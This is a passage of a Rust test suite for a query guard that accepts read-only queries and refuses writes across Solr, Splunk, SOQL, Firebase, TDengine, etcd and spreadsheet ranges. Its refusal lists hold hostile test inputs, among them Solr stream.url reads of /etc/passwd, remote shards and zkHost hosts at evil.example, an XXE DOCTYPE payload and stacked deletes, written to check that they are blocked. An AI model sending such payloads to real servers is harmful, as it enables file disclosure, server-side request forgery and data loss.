        "| union \"savedsearch:nightly\"",
        "| union inputlookup:../x",
        "| union datamodel Web",
        "index=web | append [| from savedsearch:nightly]",
        // A search may not name a saved search to run.
        "index=web savedsearch=nightly",
        "index=web SAVEDSPLUNK=nightly",
        "index=web | search savedsearch = nightly",
        "index=web [search savedsearch=nightly]",
    ]);
}

// ---------------------------------------------------------------------------
// Apache Solr (DB-047): SQL for the SQL handler, checked as SQL, or one strict
// JSON object for the JSON Request API, checked against allowlists of keys,
// request parameters, query parsers, local parameters and result
// transformers. Update commands, handler and writer switches, remote shards,
// macros and unknown parsers are refused wherever they hide.
// ---------------------------------------------------------------------------

fn solr(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Solr, text)
}

#[test]
fn solr_json_requests_and_sql_selects_are_reads() {
    for text in [
        "SELECT id, name FROM people WHERE age > 30 ORDER BY age DESC LIMIT 10",
        "select cat, count(*) from techproducts group by cat",
        "{}",
        r#"{"query": "*:*"}"#,
        r#"  {"collection": "people"}  "#,
        r#"{"collection": "tech_products-2.v1", "query": "name:ipod", "filter": ["inStock:true", "price:[0 TO 100]"],
            "fields": ["id", "name", "price"], "sort": "price asc", "limit": 10, "offset": 5}"#,
        r#"{"query": {"edismax": {"query": "ipod case", "qf": "name^2 features", "mm": "2"}}}"#,
        r##"{"query": {"bool": {"must": ["name:ipod", {"lucene": {"df": "features", "query": "power"}}],
            "must_not": [{"#excluded": "inStock:false"}]}}}"##,
        r#"{"query": "{!edismax qf='name features' mm=2}ipod", "fields": "id,name,score,[docid],twice:mul(price,2)"}"#,
        r#"{"query": "*:*", "limit": 0, "facet": {"categories": {"type": "terms", "field": "cat", "limit": 5,
            "facet": {"avg_price": "avg(price)"}}, "max_price": "max(price)"}}"#,
        r#"{"query": "{!knn f=vector topK=10}[1.0, 2.0, 3.0]"}"#,
        r#"{"query": "*:*", "filter": "{!frange l=1 u=5}div(price,2)", "params": {"df": "name", "q.op": "AND"}}"#,
        r#"{"query": "{!join from=manu_id_s to=id fromIndex=manufacturers}compName_s:Belkin"}"#,
        r#"{"query": "*:*", "filter": "{!collapse field=group_s}", "queries": {"cheap": "price:[0 TO 10]"}}"#,
        r#"{"query": "title:\"DELETE everything\" OR body:commit"}"#,
        r#"{"query": "{!tag=top}*:*", "facet": {"by_cat": {"type": "terms", "field": "cat", "domain": {"excludeTags": "top"}}}}"#,
        r#"{"query": {"parent": {"which": "type_s:parent", "query": "comment_t:great"}}}"#,
        r#"{"query": "type_s:parent", "fields": ["id", "[child limit=5]", "[explain style=nl]"]}"#,
        r#"{"query": "{!geofilt sfield=store pt=45.15,-93.85 d=5}"}"#,
        r#"{"query": "ipod", "params": {"defType": "edismax", "qf": "name", "mm": "100%"}}"#,
        r#"{"query": "{!edismax qf=$qf}ipod", "params": {"qf": "name features"}}"#,
        r#"{"query": "{!lucene df=name v='a \\'quoted\\' word'}"}"#,
    ] {
        let verdict = solr(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn solr_refuses_updates_admin_parameters_and_unknown_parsers() {
    for text in [
        // SQL that writes, and update commands in JSON.
        "DELETE FROM people",
        "SELECT 1; DELETE FROM people",
        r#"{"delete": {"query": "*:*"}}"#,
        r#"{"add": {"doc": {"id": "1"}}}"#,
        r#"{"commit": {}}"#,
        r#"{"query": "*:*", "delete": {"id": "1"}}"#,
        // Request parameters that pick another handler or writer, read files,
        // reach other hosts or turn macros back on.
        r#"{"query": "*:*", "params": {"qt": "/update"}}"#,
        r#"{"query": "*:*", "params": {"stream.body": "<delete><query>*:*</query></delete>"}}"#,
        r#"{"query": "*:*", "params": {"stream.url": "file:///etc/passwd"}}"#,
        r#"{"query": "*:*", "params": {"shards": "http://evil.example/solr/x"}}"#,
        r#"{"query": "*:*", "params": {"wt": "velocity", "v.template": "custom"}}"#,
        r#"{"query": "*:*", "params": {"expandMacros": "true"}}"#,
        r#"{"query": "*:*", "params": {"json.facet": "{x: 'sum(price)'}"}}"#,
        r#"{"query": "*:*", "params": {"rows": 1000000}}"#,
        r#"{"query": "*:*", "params": {"defType": "xmlparser"}}"#,
        r#"{"query": "*:*", "params": {"df": {"nested": "object"}}}"#,
        r#"{"query": "{!edismax v=$qq}", "params": {"qq": "x"}}"#,
        // Query parsers outside the allowlist, however they are named.
        r#"{"query": "{!xmlparser v='<!DOCTYPE a SYSTEM \"http://evil.example/x\"><a/>'}"}"#,
        r#"{"query": "{!type=xmlparser}<a/>"}"#,
        r#"{"query": "{! xmlparser}<a/>"}"#,
        r#"{"query": "{!type=$df}x", "params": {"df": "xmlparser"}}"#,
        r#"{"query": "{!XmlParser}<a/>"}"#,
        r#"{"query": "{!ltr model=m}"}"#,
        r#"{"query": "{!switch case=x}"}"#,
        r#"{"query": {"xmlparser": "<a/>"}}"#,
        r#"{"query": "*:*", "queries": {"q": {"switch": {"case": "x"}}}}"#,
        // An allowed parser with a local parameter that reaches another host.
        r#"{"query": "{!join from=a to=b fromIndex=other zkHost=evil.example:2181}x:y"}"#,
        r#"{"query": "{!join from=a to=b method=crossCollection solrUrl=http://evil.example/solr}x"}"#,
        r#"{"query": {"join": {"from": "a", "to": "b", "zkHost": "evil.example:2181", "query": "x"}}}"#,
        r#"{"query": {"lucene": {"query": "x", "zkHost": "evil.example:2181"}}}"#,
        // A forbidden parser hidden inside an allowed one, a sort, a field
        // list, a facet or a named query.
        r#"{"query": "{!edismax qf=name bq='{!xmlparser}<a/>'}x"}"#,
        r#"{"query": "{!func}query({!xmlparser v=x})"}"#,
        r#"{"query": "*:*", "sort": "query({!xmlparser v='<a/>'}) desc"}"#,
        r#"{"query": "*:*", "fields": "id,q:query({!xmlparser v='<a/>'})"}"#,
        r#"{"query": "*:*", "facet": {"x": {"type": "query", "q": "{!xmlparser}<a/>"}}}"#,
        r#"{"query": "*:*", "queries": {"x": "{!xmlparser}<a/>"}}"#,
        r#"{"query": "*:*", "facet": {"{!xmlparser}": "sum(price)"}}"#,
        r#"{"query": "{!xmlparser}<a/>"}"#,
        // Keys that reach other hosts or handlers, hidden where keys are not
        // listed one by one (a facet).
        r#"{"query": "*:*", "facet": {"x": {"type": "terms", "field": "cat",
            "domain": {"join": {"from": "a", "to": "b", "zkHost": "evil.example:2181"}}}}}"#,
        r#"{"query": "*:*", "facet": {"x": {"type": "query", "q": "*:*", "shards": "http://evil.example/solr"}}}"#,
        r#"{"query": "*:*", "facet": {"x": {"type": "query", "q": "*:*", "SolrUrl": "http://evil.example/solr"}}}"#,
        r#"{"query": "*:*", "facet": {"x": {"type": "terms", "field": "cat", "stream.url": "file:///etc/passwd"}}}"#,
        r#"{"query": "*:*", "facet": {"x": {"type": "terms", "field": "cat", "qt": "/update"}}}"#,
        // Result transformers that run queries or models of their own.
        r#"{"query": "*:*", "fields": "id,sub:[subquery]"}"#,
        r#"{"query": "*:*", "fields": ["id", "[features efi.user_query=x]"]}"#,
        // Macros, which would build a parser name after the guard has looked.
        r#"{"query": "{${p}xmlparser}<a/>", "params": {"df": "!"}}"#,
        r#"{"query": "${q}"}"#,
    ] {
        let verdict = solr(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn solr_refuses_text_that_is_not_one_request() {
    for text in [
        "",
        "   ",
        "[]",
        r#"[{"query": "*:*"}]"#,
        r#"{"query": "*:*"} trailing"#,
        r#"{"query": "*:*"}; {"delete": {}}"#,
        r#"{"query": "*:*", "query": "id:1"}"#,
        r#"{"query": "*:*", "unknown": 1}"#,
        r#"{"query": 5}"#,
        r#"{"query": null}"#,
        r#"{"query": {"lucene": "x", "edismax": "y"}}"#,
        r#"{"query": {}}"#,
        r#"{"query": "*:*", "limit": -1}"#,
        r#"{"query": "*:*", "limit": 1.5}"#,
        r#"{"query": "*:*", "offset": "5"}"#,
        r#"{"query": "*:*", "fields": [1]}"#,
        r#"{"query": "*:*", "sort": ["price asc"]}"#,
        r#"{"query": "*:*", "facet": "categories"}"#,
        r#"{"query": "*:*", "params": ["df", "name"]}"#,
        r#"{"collection": "../admin/cores", "query": "*:*"}"#,
        r#"{"collection": "-x"}"#,
        r#"{"collection": "a/b"}"#,
        r#"{"collection": ""}"#,
        r#"{"collection": 5}"#,
        r#"{"query": "{!lucene"}"#,
        r#"{"query": "{!lucene df='title}x"}"#,
        r#"{"query": "{!lucene df=}x"}"#,
        "{\"query\": \"*:*\\u0000\"}",
        "{\"query\": \"a\\u2028b\"}",
        "people | take 10",
        "MATCH (n) RETURN n",
    ] {
        let verdict = solr(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// A1 ranges, for Google Sheets and Excel Online workbooks (DB-049). A query is
// a sheet and, after `!`, at most one rectangle of cells, nothing else: no
// formula, no URL, no second range, no R1C1 or `$` reference. Names that
// need quotes are quoted with `'`, a quote inside doubled.
// ---------------------------------------------------------------------------

fn a1(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::A1, text)
}

#[test]
fn a1_ranges_of_one_sheet_are_reads() {
    for text in [
        "People",
        "People!A1:D50",
        "'My Sheet'!B:D",
        "'Jon''s Data'!A1:D5",
        "people!a1:d5",
        "People!A:A",
        "People!1:2",
        "People!A5:A",
        "People!A5:D",
        "People!B2",
        "People!D50:A1",
        "People!A1:ZZZ10000000",
        "'2024 Q1'!A1:Z1000",
        "'Données'!A1",
        "'People'",
        "'a!b'!A1",
        "'=SUM(A1)'!A1",
        "'https://evil.example'!A1",
        "_private",
        "Sheet1",
        "Sheet_2024!C3:F",
        "  People!A1:B2  \n",
    ] {
        let verdict = a1(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn a1_refuses_formulas_urls_and_more_than_one_range() {
    for text in [
        "",
        "   ",
        "=SUM(A1:B2)",
        "=IMPORTRANGE(\"https://docs.google.com/spreadsheets/d/x\", \"A1\")",
        "=1+1",
        "+SUM(A1)",
        "@A1",
        "https://docs.google.com/spreadsheets/d/abc/edit#gid=0",
        "People!A1:B2,C1:D2",
        "People!A1;People!B1",
        "People!A1:B2 People!C1",
        "People!A1\nPeople!B1",
        "SELECT * FROM people",
        "DELETE FROM people",
        "{\"path\": \"users\"}",
    ] {
        let verdict = a1(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn a1_refuses_names_and_cells_written_any_other_way() {
    for text in [
        // A sheet name with a space, or one a spreadsheet would read as a
        // cell or an R1C1 reference, must be quoted.
        "My Sheet!A1",
        "A1",
        "ab12",
        "R1C1",
        "rc",
        "Таблица!A1",
        "People\u{a0}!A1",
        "Peo\u{200b}ple",
        "\"People\"!A1",
        // Quotes that do not close, or close early.
        "'My Sheet!A1",
        "'It's'!A1",
        "''!A1",
        "'People'x!A1",
        "'Peo\u{0}ple'!A1",
        "'a\nb'!A1",
        "'a\u{2028}b'!A1",
        // A range with no sheet reads the first visible sheet: name it.
        "A1:B2",
        "B:D",
        "1:2",
        // Cells: only A1, A1:D5, A:D, 1:5 and A5:D.
        "People!",
        "People!!A1",
        "People!A1:B2:C3",
        "People!A",
        "People!1",
        "People!A1:5",
        "People!1:A5",
        "People!A:5",
        "People!1:B",
        "People!A1:",
        "People!:A1",
        "People!$A$1:$B$2",
        "People!R1C1:R2C2",
        "People!R[3]C[1]",
        "People!AAAA1",
        "People!A0",
        "People!A01",
        "People!A100000000",
        "People!A10000001",
        "People A1",
        "People! A1",
        "People !A1",
        "People!A1 -- note",
        "People!A1/*x*/",
        "People!a1:b2!c3",
        "People!A1:B2'",
        "People!A1#",
    ] {
        let verdict = a1(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// SOQL (Salesforce, DB-049): one SELECT, with relationship subqueries in its
// field list and semi-joins in its WHERE. Clauses that change records (FOR
// VIEW and FOR REFERENCE set last-viewed dates, UPDATE TRACKING and UPDATE
// VIEWSTAT update article statistics, FOR UPDATE locks), SOSL, DML, Apex and
// text Salesforce would read another way are refused.
// ---------------------------------------------------------------------------

fn soql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Soql, text)
}

#[test]
fn soql_selects_are_reads() {
    for text in [
        "SELECT Id, Name FROM Account",
        "select id, name from account where name = 'Acme' limit 10",
        "SELECT Name, (SELECT LastName FROM Contacts) FROM Account",
        "SELECT Id FROM Contact WHERE AccountId IN (SELECT Id FROM Account WHERE Industry = 'Tech')",
        "SELECT Name, Owner.Name, Account.Owner.Email FROM Contact ORDER BY Name ASC NULLS LAST LIMIT 5 OFFSET 10",
        "SELECT COUNT() FROM Account",
        "SELECT Industry, COUNT(Id) total FROM Account GROUP BY Industry HAVING COUNT(Id) > 1",
        "SELECT Id FROM Opportunity WHERE CloseDate = LAST_N_DAYS:30 AND Amount > 1000.50",
        "SELECT Id FROM Event WHERE CreatedDate > 2024-01-01T00:00:00Z",
        "SELECT Id FROM Event WHERE CreatedDate > 2024-01-01T00:00:00+05:00 AND Amount__c < -5",
        "SELECT Id FROM Account WHERE Name LIKE 'For%' AND Description != 'UPDATE TRACKING; DELETE'",
        "SELECT Id FROM Account WHERE Name = 'O\\'Reilly' OR Name = 'back\\\\slash'",
        "SELECT FIELDS(STANDARD) FROM Account LIMIT 200",
        "SELECT TYPEOF What WHEN Account THEN Phone ELSE Name END FROM Event",
        "SELECT Id FROM Account USING SCOPE mine",
        "SELECT Id FROM Account WITH SECURITY_ENFORCED",
        "SELECT Title FROM KnowledgeArticleVersion WHERE PublishStatus = 'Online' WITH DATA CATEGORY Geography__c ABOVE usa__c",
        "SELECT Name FROM Account WHERE Id IN ('001000000000001', '001000000000002')",
        "SELECT Id FROM Account WHERE Type__c INCLUDES ('a;b')",
        "SELECT CALENDAR_YEAR(CreatedDate), SUM(Amount) FROM Opportunity GROUP BY ROLLUP(CALENDAR_YEAR(CreatedDate))",
        "SELECT Id FROM Opportunity WHERE Amount > USD5000",
        "SELECT Update__c, For__c, Delete__c FROM Custom__c",
        "SELECT Name FROM Account WHERE Name = 'Café'",
        "SELECT Name\nFROM Account\n\tWHERE Name != null\r\nLIMIT 3",
        "SELECT Name FROM Account WHERE Name = 'x' AND (Industry = 'a' OR Industry = 'b')",
    ] {
        let verdict = soql(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn soql_refuses_clauses_that_change_records_and_every_write() {
    for text in [
        "SELECT Id FROM Account FOR VIEW",
        "SELECT Id FROM Account FOR REFERENCE",
        "SELECT Id FROM Account LIMIT 1 FOR UPDATE",
        "SELECT Id FROM KnowledgeArticleVersion UPDATE TRACKING",
        "SELECT Id FROM KnowledgeArticleVersion UPDATE VIEWSTAT",
        "select id from account for view",
        "SELECT Id FROM Account LIMIT 1 for   reference",
        "SELECT Id FROM Account\nFOR\nVIEW",
        "SELECT Name, (SELECT Id FROM Contacts FOR VIEW) FROM Account",
        "SELECT Id FROM Account WHERE Id IN (SELECT AccountId FROM Contact FOR REFERENCE)",
        "SELECT Id FROM Account SET OPTIONS x",
        "UPDATE Account SET Name = 'x'",
        "DELETE FROM Account",
        "DELETE [SELECT Id FROM Account]",
        "INSERT INTO Account (Name) VALUES ('x')",
        "UPSERT Account",
        "MERGE Account",
        "UNDELETE Account",
        "SELECT Id FROM Account WHERE Name = 'x' DELETE",
    ] {
        let verdict = soql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn soql_refuses_anything_but_one_plain_select() {
    for text in [
        "",
        "   ",
        "FIND {Acme} IN ALL FIELDS RETURNING Account(Name)",
        "SELECT Id FROM Account; DELETE FROM Account",
        "SELECT Id FROM Account;",
        "SELECT Id FROM Account SELECT Id FROM Contact",
        "SELECT Id FROM Account WHERE Id IN (SELECT Id FROM Contact",
        "SELECT Id FROM Account)",
        "SELECT Id FROM Account -- note",
        "SELECT Id FROM Account /* note */",
        "SELECT Id FROM Account // note",
        "SELECT Id FROM Account WHERE Name = \"x\"",
        "SELECT Id FROM Account WHERE Name = 'unterminated",
        "SELECT Id FROM Account WHERE Name = 'x\\'",
        "SELECT Id FROM Account WHERE Name = 'a\u{0}b'",
        "SELECT Id FROM Account WHERE Name = 'line\nbreak'",
        "SELECT * FROM Account",
        "SELECT Id FROM Account WHERE Id = {!id}",
        "SELECT Id FROM Acc\u{0435}unt",
        "SELECT\u{a0}Id FROM Account",
        "SELECT Id FROM Account WHERE Name = 'x' \\",
        "SELECT Id FROM Account WHERE Name = 'x' $",
        "SELECT Id FROM Account WHERE Name = 'x' `y`",
        "SELECT Id FROM [Account]",
        "System.debug('x')",
        "insert new Account(Name='x');",
        "Database.delete([SELECT Id FROM Account])",
        "People!A1:B2",
        "{\"path\": \"users\"}",
        "WITH x AS (SELECT 1) SELECT * FROM x",
        "EXPLAIN SELECT Id FROM Account",
    ] {
        let verdict = soql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// Firebase Realtime Database (DB-051): one strict JSON object naming a path
// and, optionally, the documented filters (orderBy, startAt, endAt, equalTo,
// limitToFirst, limitToLast). Any other key (shallow, print, callback,
// format, a method override ...) and any path segment that could change the
// request (`.json`, `?`, `#`, `..`, `$`, control characters) is refused.
// ---------------------------------------------------------------------------

fn rtdb(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Rtdb, text)
}

#[test]
fn rtdb_reads_of_one_path_are_reads() {
    for text in [
        r#"{"path": "users"}"#,
        r#"{"path": "users/alice/posts", "limitToFirst": 10}"#,
        r#"{"path": "users", "orderBy": "age", "startAt": 18, "limitToFirst": 10}"#,
        r#"{"path": "users", "orderBy": "$key", "startAt": "a", "endAt": "m"}"#,
        r#"{"path": "scores", "orderBy": "$value", "limitToLast": 3}"#,
        r#"{"path": "users", "orderBy": "address/city", "equalTo": "Oslo"}"#,
        r#"{"path": "flags", "orderBy": "active", "equalTo": true}"#,
        r#"{"path": "items", "orderBy": "$priority"}"#,
        r#"{"path": ""}"#,
        r#"{"path": "users", "orderBy": "score", "startAt": 1.5, "endAt": 1e3}"#,
        r#"{"path": "we\"ird key/with spaces"}"#,
        r#"{"path": "café/日本"}"#,
        r#"  {"limitToFirst": 5, "path": "users"}  "#,
    ] {
        let verdict = rtdb(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn rtdb_refuses_every_option_beyond_the_documented_filters() {
    for text in [
        r#"{"path": "users", "shallow": true}"#,
        r#"{"path": "users", "print": "silent"}"#,
        r#"{"path": "users", "x-http-method-override": "DELETE"}"#,
        r#"{"path": "users", "X-HTTP-Method-Override": "PUT"}"#,
        r#"{"path": "users", "callback": "f"}"#,
        r#"{"path": "users", "format": "export"}"#,
        r#"{"path": "users", "download": "users.json"}"#,
        r#"{"path": "users", "auth": "secret"}"#,
        r#"{"path": "users", "access_token": "x"}"#,
        r#"{"path": "users", "timeout": "1s"}"#,
        r#"{"path": "users", "ns": "other-db"}"#,
        r#"{"path": "users", "writeSizeLimit": "unlimited"}"#,
        r#"{"path": "users", "method": "DELETE"}"#,
        r#"{"path": "users", "set": {"a": 1}}"#,
        r#"{"path": "users", "data": {}}"#,
        r#"{"path": "users", "limitToFirst": 1, "limitToLast": 1}"#,
        r#"{"path": "users", "orderBy": "age", "equalTo": 1, "startAt": 0}"#,
        r#"{"path": "users", "orderBy": "age", "equalTo": 1, "endAt": 9}"#,
        r#"{"path": "users", "startAt": 1}"#,
        r#"{"path": "users", "orderBy": "$key", "startAt": 5}"#,
    ] {
        let verdict = rtdb(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn rtdb_refuses_paths_and_values_that_could_change_the_request() {
    for text in [
        "",
        "{}",
        "[]",
        r#""users""#,
        r#"{"path": "users"} trailing"#,
        r#"{"path": "users", "path": "admin"}"#,
        r#"{"path": 5}"#,
        r#"{"path": ["users"]}"#,
        r#"{"path": null}"#,
        r#"{"path": "users.json"}"#,
        r#"{"path": "users?print=silent"}"#,
        r#"{"path": "users#x"}"#,
        r#"{"path": "../admin"}"#,
        r#"{"path": "users/../x"}"#,
        r#"{"path": "users/./x"}"#,
        r#"{"path": "$key"}"#,
        r#"{"path": "users/$uid"}"#,
        r#"{"path": "users//x"}"#,
        r#"{"path": "/users"}"#,
        r#"{"path": "users/"}"#,
        r#"{"path": "users[0]"}"#,
        r#"{"path": "a%2Fb"}"#,
        r#"{"path": "a\\b"}"#,
        "{\"path\": \"a\\u0000b\"}",
        "{\"path\": \"a\\u007fb\"}",
        "{\"path\": \"a\\u2028b\"}",
        "{\"path\": \"a\\nb\"}",
        r#"{"path": "users", "orderBy": ""}"#,
        r#"{"path": "users", "orderBy": "$keys"}"#,
        r#"{"path": "users", "orderBy": "a.b"}"#,
        r#"{"path": "users", "orderBy": "$value/x"}"#,
        r#"{"path": "users", "orderBy": "a//b"}"#,
        r#"{"path": "users", "orderBy": 5}"#,
        r#"{"path": "users", "limitToFirst": 0}"#,
        r#"{"path": "users", "limitToFirst": -1}"#,
        r#"{"path": "users", "limitToFirst": 1.5}"#,
        r#"{"path": "users", "limitToFirst": "10"}"#,
        r#"{"path": "users", "limitToLast": 99999999999999999999}"#,
        r#"{"path": "users", "orderBy": "age", "startAt": {"a": 1}}"#,
        r#"{"path": "users", "orderBy": "age", "startAt": [1]}"#,
        r#"{"path": "users", "orderBy": "age", "startAt": null}"#,
        "SELECT * FROM users",
        "People!A1",
    ] {
        let verdict = rtdb(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
    let deep = format!("{{\"path\": \"{}\"}}", vec!["a"; 33].join("/"));
    assert!(!rtdb(&deep).allowed_read_only(), "33 levels");
    let long = format!("{{\"path\": \"{}\"}}", "k".repeat(769));
    assert!(!rtdb(&long).allowed_read_only(), "a 769-byte key");
}

// ---------------------------------------------------------------------------
// Lakehouse sources through DuckDB (DB-048): the DuckLake, Iceberg and Delta
// functions that rewrite, expire, delete or register files are refused
// wherever they are called; the ones that only describe a table are reads.
// ---------------------------------------------------------------------------

#[test]
fn lakehouse_maintenance_functions_are_refused() {
    check_refused(&[
        "SELECT * FROM ducklake_expire_snapshots('lake', older_than => now())",
        "CALL ducklake_cleanup_old_files('lake', cleanup_all => true)",
        "SELECT * FROM ducklake_delete_orphaned_files('lake')",
        "FROM ducklake_merge_adjacent_files('lake')",
        "SELECT * FROM ducklake_rewrite_data_files('lake')",
        "SELECT * FROM ducklake_flush_inlined_data('lake')",
        "SELECT * FROM ducklake_add_data_files('lake', 'people', '/tmp/x.parquet')",
        "SELECT * FROM ducklake_set_option('lake', 'parquet_compression', 'zstd')",
        "SELECT * FROM ducklake_set_commit_message('lake', 'me', 'note')",
        "SELECT * FROM ducklake_commit('lake')",
        "SELECT * FROM iceberg_expire_snapshots('ice.app.people')",
        "SELECT * FROM iceberg_rewrite_data_files('ice.app.people')",
        "SELECT * FROM iceberg_rollback_to_snapshot('ice.app.people', 1)",
        "SELECT * FROM iceberg_to_ducklake('ice', 'lake')",
        "SELECT * FROM delta_set_transaction_version('t', 1)",
        "SELECT 1 FROM people WHERE id IN (SELECT 1 FROM ducklake_expire_snapshots('lake'))",
        "WITH x AS (SELECT * FROM DuckLake_Cleanup_Old_Files('lake')) SELECT * FROM x",
        "SELECT * FROM \"ducklake_expire_snapshots\"('lake')",
    ]);
}

#[test]
fn lakehouse_inspection_functions_are_reads() {
    check(
        &[
            "SELECT * FROM ducklake_snapshots('lake')",
            "SELECT * FROM ducklake_table_info('lake')",
            "SELECT * FROM ducklake_table_changes('lake', 'main', 'people', 1, 2)",
            "SELECT * FROM iceberg_snapshots('ice.app.people')",
            "SELECT * FROM iceberg_metadata('ice.app.people')",
            "SELECT * FROM read_avro('people.avro')",
            "SELECT * FROM ST_Read('cities.gpkg', layer = 'cities')",
            // Columns that happen to share a name are only names.
            "SELECT ducklake_expire_snapshots, iceberg_to_ducklake FROM people",
        ],
        Kind::Read,
    );
}

// ---------------------------------------------------------------------------
// TDengine (DB-052) runs through the shared SQL guard. Its own statements
// that write, act on the cluster or start background work (streams, topics,
// TSMAs, compaction, vgroup moves, kills, file loads) must all be refused;
// SHOW, DESCRIBE, EXPLAIN and its windowed SELECTs are reads.
// ---------------------------------------------------------------------------

#[test]
fn tdengine_shows_describes_and_windowed_selects_are_reads() {
    check(
        &[
            "SHOW DATABASES",
            "SHOW power.STABLES",
            "SHOW TABLES",
            "SHOW CREATE TABLE power.meters",
            "SHOW CREATE STABLE power.meters",
            "SHOW CREATE DATABASE power",
            "SHOW TABLE DISTRIBUTED power.meters",
            "SHOW TAGS FROM d1001 FROM power",
            "SHOW STREAMS",
            "SHOW TOPICS",
            "SHOW GRANTS",
            "SHOW VARIABLES",
            "DESCRIBE power.meters",
            "DESC meters",
            "SELECT LAST_ROW(*) FROM power.meters",
            "SELECT _wstart, AVG(current) FROM power.meters WHERE ts > NOW - 1h INTERVAL(10m) FILL(PREV)",
            "SELECT tbname, MAX(voltage) FROM meters PARTITION BY tbname SLIMIT 5",
            "SELECT * FROM meters STATE_WINDOW(voltage)",
            "SELECT COUNT(*) FROM meters EVENT_WINDOW START WITH voltage > 220 END WITH voltage <= 220",
            "SELECT _wstart, COUNT(*) FROM meters SESSION(ts, 10m)",
            "SELECT SERVER_VERSION()",
            "SELECT table_name FROM information_schema.ins_tables WHERE db_name = 'power' AND type = 'NORMAL_TABLE'",
            "SELECT `ts`, `current` FROM `power`.`meters` LIMIT 10",
            "EXPLAIN SELECT * FROM meters",
            // TDengine spells EXPLAIN's verbosity as a boolean.
            "EXPLAIN VERBOSE true SELECT COUNT(*) FROM meters",
            "EXPLAIN ANALYZE VERBOSE false SELECT COUNT(*) FROM meters",
        ],
        Kind::Read,
    );
}

#[test]
fn tdengine_writes_background_work_and_cluster_actions_are_refused() {
    check_refused(&[
        // Background work that writes on its own.
        "CREATE STREAM avg_vol INTO avg_vol_s AS SELECT _wstart, AVG(voltage) FROM meters PARTITION BY tbname INTERVAL(1m)",
        "CREATE STREAM IF NOT EXISTS s1 TRIGGER AT_ONCE INTO out AS SELECT * FROM meters",
        "CREATE TOPIC topic_meters AS SELECT ts, current FROM power.meters",
        "CREATE TSMA tsma1 ON power.meters FUNCTION(AVG(current)) INTERVAL(5m)",
        "CREATE SMA INDEX sma1 ON meters FUNCTION(MAX(current)) INTERVAL(5m)",
        "PAUSE STREAM avg_vol",
        "RESUME STREAM avg_vol",
        "RECALCULATE STREAM avg_vol FROM '2025-01-01 00:00:00'",
        "DROP STREAM avg_vol",
        "DROP TOPIC topic_meters",
        "DROP TSMA tsma1",
        // Rows written from a file, by auto-creating a table, or from a query.
        "INSERT INTO d1001 FILE '/tmp/csvfile.csv'",
        "INSERT INTO d1001 USING meters TAGS ('California.SanFrancisco', 2) VALUES (NOW, 10.2, 219, 0.32)",
        "INSERT INTO power.d1001 SELECT * FROM power.d1002",
        "DELETE FROM meters WHERE ts < NOW - 30d",
        // Acting on queries, connections and the cluster.
        "KILL QUERY '6:20'",
        "KILL CONNECTION 5",
        "KILL TRANSACTION 3",
        "KILL COMPACT 1",
        "BALANCE VGROUP",
        "BALANCE VGROUP LEADER",
        "REDISTRIBUTE VGROUP 2 DNODE 1 DNODE 2",
        "MERGE VGROUP 2 3",
        "SPLIT VGROUP 4",
        "COMPACT DATABASE power",
        "COMPACT VGROUPS IN (1, 2)",
        "TRIM DATABASE power",
        "FLUSH DATABASE power",
        "S3MIGRATE DATABASE power",
        "SSMIGRATE DATABASE power",
        "ASSIGN LEADER FORCE",
        "RESET QUERY CACHE",
        "RESTORE DNODE 1",
        "RESTORE VNODE ON DNODE 1",
        "ALTER DNODE 1 'debugFlag' '143'",
        "ALTER LOCAL 'debugFlag' '143'",
        "ALTER ALL DNODES 'monitor' '1'",
        "ALTER DATABASE power KEEP 3650",
        "ALTER STABLE meters ADD COLUMN phase FLOAT",
        "CREATE DATABASE power KEEP 365",
        "USE power",
        "CREATE USER reader PASS 'x' SYSINFO 0",
        "GRANT READ ON power.* TO reader",
        "REVOKE ALL ON power.* FROM reader",
        "CREATE FUNCTION bit_and AS '/udf/bitand.so' OUTPUTTYPE INT",
        "CREATE ANODE '127.0.0.1:6090'",
        "UPDATE ALL ANODES",
        "CREATE MNODE ON DNODE 1",
        "CREATE QNODE ON DNODE 1",
        "CREATE SNODE ON DNODE 1",
        "CREATE DNODE 'h2:6030'",
        "DROP DNODE 2",
        "CREATE VIEW v AS SELECT * FROM meters",
        // Hidden behind a read.
        "SELECT * FROM meters; DELETE FROM meters",
        "SELECT 1 KILL QUERY '6:20'",
        "EXPLAIN ANALYZE INSERT INTO d1001 VALUES (NOW, 1)",
        "EXPLAIN VERBOSE true DELETE FROM meters",
        "EXPLAIN VERBOSE true CREATE STREAM s INTO o AS SELECT * FROM meters",
    ]);
}

// ---------------------------------------------------------------------------
// etcd (DB-052): one strict JSON object naming one key or one key prefix,
// with an optional limit, revision and keys-only flag. Nothing else can be
// named, so no put, delete, transaction, lease or watch can be asked for.
// ---------------------------------------------------------------------------

fn etcd(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Etcd, text)
}

#[test]
fn etcd_key_and_prefix_reads_are_reads() {
    for text in [
        r#"{"key": "/app/name"}"#,
        r#"{"prefix": "/app/config/", "limit": 100}"#,
        r#"{"prefix": ""}"#,
        r#"{"key": "/app/name", "revision": 42}"#,
        r#"{"prefix": "/app/", "keys_only": true}"#,
        r#"  {"prefix": "/a/", "limit": 0, "keys_only": false}  "#,
        r#"{"key": "DELETE FROM people"}"#,
